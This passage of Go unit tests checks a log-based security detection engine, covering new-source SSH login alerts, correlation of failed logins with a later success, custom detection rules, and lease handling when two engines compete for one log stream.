	e.advance(time.Minute)
	n, err := e.engine("a").RunOnce(e.ctx)
	e.must(err)
	if n == 0 || e.count(`SELECT count(*) FROM security_rule_streams WHERE org_id = $1 AND behind`, e.org) != 1 {
		t.Fatal("one run was not supposed to read all of it")
	}
	e.tick(e.engine("b"), 0)
	if got := len(e.items("openlog.suspicious-command")); got != 10 {
		t.Fatalf("%d findings, want 10", got)
	}
}

func TestEngineLearnsSourcesForSevenDaysPerHost(t *testing.T) {
	e := newEngineEnv(t)
	const rule = "openlog.ssh-login-new-source"
	en := e.engine("a")
	e.tick(en, 0)
	e.log(e.clock().Add(10*time.Second), "h1", "sshd", accepted("deploy", "203.0.113.7"))
	e.tick(en, time.Minute)
	e.want(rule)
	e.tick(en, 6*24*time.Hour)
	e.log(e.clock().Add(10*time.Second), "h2", "sshd", accepted("deploy", "203.0.113.7")) // a host that has just appeared
	e.tick(en, time.Minute)
	e.tick(en, 2*24*time.Hour) // h1 has learned, h2 has not
	at := e.clock().Add(10 * time.Second)
	e.log(at, "h1", "sshd", accepted("deploy", "203.0.113.7"))
	e.log(at, "h1", "sshd", accepted("deploy", "198.51.100.9"))
	e.log(at, "h2", "sshd", accepted("deploy", "198.51.100.9"))
	e.tick(en, time.Minute)
	e.want(rule, "h1 deploy from 198.51.100.9 x1")

	// Once a person has looked at the source, it is known.
	f := e.only()
	_, err := e.s.SetStatus(e.ctx, e.org, []string{f.ID}, StatusResolved, "", e.actor)
	e.must(err)
	e.log(e.clock().Add(10*time.Second), "h1", "sshd", accepted("deploy", "198.51.100.9"))
	e.tick(en, time.Minute)
	if e.only().Status != StatusResolved {
		t.Fatal("a known source was reported again")
	}
}

func TestEngineCorrelatesFailuresWithTheLogin(t *testing.T) {
	e := newEngineEnv(t)
	en := e.engine("a")
	e.tick(en, 0)
	at := e.clock().Add(5 * time.Second)
	for i := range 6 {
		e.log(at.Add(time.Duration(i)*time.Second), "h1", "sshd", "Failed password for invalid user admin from 203.0.113.7 port 50122 ssh2")
		e.log(at.Add(time.Duration(i)*time.Second), "h2", "sshd", "Failed password for admin from 198.51.100.9 port 50122 ssh2")
	}
	login := func(ip string) string { return "Accepted password for admin from " + ip + " port 50130 ssh2" }
	e.log(at.Add(10*time.Second), "h1", "sshd", login("203.0.113.7"))
	e.log(at.Add(10*time.Second), "h2", "sshd", login("203.0.113.7")) // the failures were another host's
	e.tick(en, time.Minute)
	e.want("openlog.ssh-success-after-failures", "h1 admin from 203.0.113.7 x1")
	e.want("openlog.ssh-password-login", "h1 admin x1", "h2 admin x1")
}

func TestOwnRulesAndSwitches(t *testing.T) {
	e := newEngineEnv(t)
	const src = "title: Backup failed\nid: acme.backup\nlevel: low\nlogsource: {service: backup}\ndetection: {s: {message|contains: 'backup failed'}, condition: s}\n"
	_, err := e.s.SaveRule(e.ctx, e.org, "", src, true, e.actor)
	e.must(err)
	if _, err := e.s.SaveRule(e.ctx, e.org, "", src, true, e.actor); !errors.Is(err, ErrConflict) {
		t.Fatalf("the same id twice: %v", err)
	}
	if _, err := e.s.SaveRule(e.ctx, e.org, "", strings.Replace(src, "acme.backup", "openlog.backup", 1), true, e.actor); err == nil {
		t.Fatal("an id of the built-in rules was accepted")
	}
	e.must(e.s.SetRuleEnabled(e.ctx, e.org, "openlog.password-changed", false, e.actor))
	if !errors.Is(e.s.SetRuleEnabled(e.ctx, e.org, "nope", false, e.actor), ErrNotFound) {
		t.Fatal("an unknown rule was switched")
	}
	en := e.engine("a")
	e.tick(en, 0)
	at := e.clock().Add(10 * time.Second)
	e.log(at, "h1", "backup", "nightly BACKUP failed")
	e.log(at, "h1", "passwd", "pam_unix(passwd:chauthtok): password changed for bob")
	e.tick(en, time.Minute)
	e.want("acme.backup", "h1  x1")
	e.want("openlog.password-changed")
}

func TestTwoEnginesDoNotRunOneStreamAtOnce(t *testing.T) {
	e := newEnv(t)
	got, err := e.s.claimStreams(e.ctx, "a", 1000)
	e.must(err)
	mine := func(l []stream) *stream {
		for i := range l {
			if l[i].OrgID == e.org {
				return &l[i]
			}
		}
		return nil
	}
	st := mine(got)
	if st == nil {
		t.Fatal("not claimed")
	}
	again, err := e.s.claimStreams(e.ctx, "b", 1000)
	e.must(err)
	if mine(again) != nil {
		t.Fatal("claimed twice")
	}
	e.exec(`UPDATE security_rule_streams SET lease_until = now() - interval '1 second' WHERE org_id = $1`, e.org) // a died
	again, err = e.s.claimStreams(e.ctx, "b", 1000)
	e.must(err)
	if mine(again) == nil {
		t.Fatal("not taken over")
	}
	if err := e.s.finishStream(e.ctx, "a", st, time.Minute, ""); !errors.Is(err, ErrLeaseLost) {
		t.Fatalf("the former owner moved the cursor: %v", err)
	}
}
